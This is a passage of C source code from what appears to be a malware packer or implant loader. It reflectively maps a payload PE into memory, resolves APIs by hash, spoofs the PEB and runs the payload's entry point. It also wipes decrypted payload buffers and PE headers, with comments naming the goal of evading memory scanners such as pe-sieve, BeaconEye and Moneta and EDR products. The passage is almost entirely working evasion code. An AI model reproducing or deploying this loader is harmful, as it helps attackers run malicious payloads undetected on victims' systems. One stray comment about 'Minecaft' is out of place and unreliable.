     *  VirtualAddress < SizeOfImage and the source range inside the file.
     *  SizeOfRawData > VirtualSize is legal (FileAlignment padding) and fits
     *  the image in spec-compliant PEs; the clamp only bites malformed ones. */
    PIMAGE_SECTION_HEADER pSec = IMAGE_FIRST_SECTION(pNt);
    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        DWORD rawSize = pSec[i].SizeOfRawData;
        if (rawSize > 0) {
            DWORD imgAvail = sizeOfImage - pSec[i].VirtualAddress;
            if (rawSize > imgAvail) rawSize = imgAvail;
            memcpy(
                pBase + pSec[i].VirtualAddress,
                pPeFile + pSec[i].PointerToRawData,
                rawSize
            );
        }
    }

    /* 4.5 Drop the plaintext source. The image is now a self-contained copy, but
     *  pPeFile is a second full plaintext of the payload — and for an EXE its
     *  entry point never returns, so the caller's wipe runs only after teardown.
     *  Move the headers into a throw-away scratch instead and wipe the source;
     *  every header read below goes through the scratch copy. */
    DWORD hdrCopy = sizeOfHeaders;
    /* A malformed PE can place the section table (or the whole header block) past
     * SizeOfHeaders — the scratch has to cover whatever is still read through pNt.
     * The validator guarantees hdrEnd stays inside the source buffer. */
    ULONGLONG hdrEnd = (ULONGLONG)((PBYTE)pSec - pPeFile) +
        (ULONGLONG)pNt->FileHeader.NumberOfSections * sizeof(IMAGE_SECTION_HEADER);
    if (hdrEnd > hdrCopy) hdrCopy = (DWORD)hdrEnd;
    PVOID  pScratch = NULL;
    SIZE_T scratchSize = (SIZE_T)hdrCopy;
    if (!NT_SUCCESS(pNtAllocateVirtualMemory((HANDLE)-1, &pScratch, 0, &scratchSize,
                                             MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE)))
        return 0xC0000017;   /* STATUS_NO_MEMORY — never run with the source resident */

    PIMAGE_NT_HEADERS pNtCopy = (PIMAGE_NT_HEADERS)((PBYTE)pScratch + pDos->e_lfanew);
    memcpy(pScratch, pPeFile, hdrCopy);
    memset(pPeFile, 0, peFileSize);
    pNt = pNtCopy;

    /* 5. Relocations (if allocation address != ImageBase) */
    if (!FixBaseRelocations(pBase, pNt)) return 108;

    /* 6. Resolve IAT */
    if (!FixImportAddressTable(pBase, pNt)) return 105;

    /* 7. Set per-section memory protection */
    FixMemPermissions(pBase, pNt);

    /* 8. Register x64 SEH exception table – CRITICAL!
     *
     *  Without RtlAddFunctionTable, Windows cannot handle exceptions
     *  (SEH/C++ exceptions) in our code and every exception = crash.
     *  Program Minecaft allows it to work for sure. 
     */
    PIMAGE_DATA_DIRECTORY pExceptDir =
        &pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];
    if (pExceptDir->Size && pExceptDir->VirtualAddress) {
        pfnRtlAddFunctionTable pAddFuncTable = (pfnRtlAddFunctionTable)GetProcAddressH(
            GetModuleHandleH(g_Hash_ntdll), g_Hash_RtlAddFunctionTable);
        if (pAddFuncTable) {
            PIMAGE_RUNTIME_FUNCTION_ENTRY pRtFunc =
                (PIMAGE_RUNTIME_FUNCTION_ENTRY)(pBase + pExceptDir->VirtualAddress);
            DWORD entryCount =
                (pExceptDir->Size / sizeof(IMAGE_RUNTIME_FUNCTION_ENTRY));
            pAddFuncTable(pRtFunc, entryCount, (DWORD64)pBase);
        }
    }

    /* 9. NtFlushInstructionCache – flush instruction cache */
    {
        SIZE_T flushSize = (SIZE_T)sizeOfImage;
        pNtFlushInstructionCache((HANDLE)-1, pBase, flushSize);
    }

    /* 9.5 Cache every header field read after the handoff, then drop the scratch.
     *
     *  The EP call below does not return for an EXE payload and the DLL header
     *  wipe runs after DllMain — both would be a use-after-free via pNt. */
    BOOL  bIsDll              = (pNt->FileHeader.Characteristics & IMAGE_FILE_DLL) != 0;
    DWORD addressOfEntryPoint = pNt->OptionalHeader.AddressOfEntryPoint;
    DWORD tlsDirRva           = pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS].VirtualAddress;
    DWORD tlsDirSize          = pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS].Size;

    /* Zero the header scratch before releasing it. The payload itself was
     * already wiped from the source buffer; this is defense in depth. */
    memset(pScratch, 0, hdrCopy);   /* header copy only — the payload is gone */
    SIZE_T freeSize = 0;
    pNtFreeVirtualMemory((HANDLE)-1, &pScratch, &freeSize, MEM_RELEASE);

    /* WE ARE DONE WITH SYSCALLS - CLEANUP OPSEC BEFORE HANDING OVER TO PAYLOAD */
    if (PreExecuteCb) PreExecuteCb();

    /* 10. TLS Callbacks (if exist) – run them before EP */
    if (tlsDirSize && tlsDirRva) {
        PIMAGE_TLS_DIRECTORY pTls =
            (PIMAGE_TLS_DIRECTORY)(pBase + tlsDirRva);
        PIMAGE_TLS_CALLBACK* ppCb = (PIMAGE_TLS_CALLBACK*)pTls->AddressOfCallBacks;
        if (ppCb) {
            while (*ppCb) {
                (*ppCb)((LPVOID)pBase, DLL_PROCESS_ATTACH, NULL);
                ppCb++;
            }
        }
    }

    /* 11. Replace ImageBaseAddress in PEB so payload thinks it's the main module */
#if defined(_M_X64)
    PPEB pPeb = (PPEB)__readgsqword(0x60);
#else
    PPEB pPeb = (PPEB)__readfsdword(0x30);
#endif
    pPeb->Reserved3[1] = pBase;

    /* The main module's LDR entry keeps the packed image's DllBase/SizeOfImage.
     * LdrpModuleBaseAddressIndex keys on those fields live, so rewriting them
     * desyncs RtlPcToFileHeader / GetModuleHandleExW(FROM_ADDRESS). The names
     * and ImagePathName/CommandLine are spoofed by Opsec_SpoofPeb; the payload
     * base is exposed through PEB->ImageBaseAddress. */

    /* 12. Wipe PE headers from the mapped image (DLL payloads only; deferred
     * until after DllMain/export returns, below).
     *
     * Zeroing the MZ/PE headers defeats signature scans (pe-sieve, BeaconEye, Moneta)
     * that fingerprint reflectively-loaded modules by looking for "MZ" at the base.
     *
     * EXE payloads are excluded: the MSVC CRT startup reads its own PE headers via
     * PEB->ImageBaseAddress immediately after the entry point is called — it uses
     * them to locate LoadConfig (security cookie), exception tables, and other
     * metadata.  Zeroing e_lfanew collapses all DataDirectory lookups to pBase+0,
     * producing null-pointer dereferences in rpcrt4 / ntdll initialisation.
     *
     * DLL payloads are safe: DllMain does not trigger CRT startup and background
     * threads spawned from DllMain do not re-parse the DLL's own PE headers. */
	// Cleanup moved after entrypoint execution to allow payload to read headers during initialization

    /* 13. Run EntryPoint */

    if (bIsDll) {
        /* Call DllMain only when EP is non-zero — shellcode-style DLLs often set it to 0 */
        if (addressOfEntryPoint != 0) {
            DLLMAIN_T pDllMain = (DLLMAIN_T)(pBase + addressOfEntryPoint);
            pDllMain((HINSTANCE)pBase, DLL_PROCESS_ATTACH, NULL);
        }

        /* Optionally invoke a named export identified by its fixed-seed Djb2 hash.
         * exportHash == 0 means no export call was requested (EXE payloads also skip this). */
        if (exportHash != 0) {
            FARPROC pExport = FindExportByHash(pBase, exportHash, exportSeed);
            if (pExport) {
                EXPORT_FUNC_T pFunc = (EXPORT_FUNC_T)pExport;
                /* Pass the arg string if non-empty, otherwise NULL */
                LPCSTR arg = (pExportArg && *pExportArg) ? pExportArg : NULL;
                pFunc(arg);
            }
        }
    } else {
        /* EXE header pages stay mapped for the payload's lifetime (MSVC CRT
         * startup re-reads them via PEB->ImageBaseAddress), but nothing
         * legitimately writes to them. Drop the W bit before EP so a memory
         * scanner sees an RO page instead of an RW page holding a plaintext
         * MZ header. Soft-fail: a failed protect must not abort execution. */
        PVOID  pHdrBase = (PVOID)pBase;
        SIZE_T hdrSize  = (SIZE_T)sizeOfHeaders;
        DWORD  dwHdrOld = 0;
        NTSTATUS hdrStatus =
            pNtProtectVirtualMemory((HANDLE)-1, &pHdrBase, &hdrSize, PAGE_READONLY, &dwHdrOld);
        if (!NT_SUCCESS(hdrStatus)) g_OpsecDiag |= OPSEC_DIAG_PE_HEADER_RO_FAIL;

        void (*pMain)(void) = (void (*)(void))(pBase + addressOfEntryPoint);
        pMain();
    }

	// Headers stay readable through DllMain/export initialisation, then DLL
    // headers are wiped after those return. Threads/timers created during
    // DllMain may already exist, so this is not strictly before all postex
    // activity. EXE headers remain mapped for CRT startup.
    // EXE payloads often need their headers for CRT startup and are less likely to be scanned by EDRs, so we leave them intact.
    if (bIsDll) {
        /* Header pages remain PAGE_READWRITE (initial NtAllocateVirtualMemory
         * protection); FixMemPermissions only covers sections (VirtualAddress > 0). */
        memset(pBase, 0, sizeOfHeaders);
    }

    return 0;
}
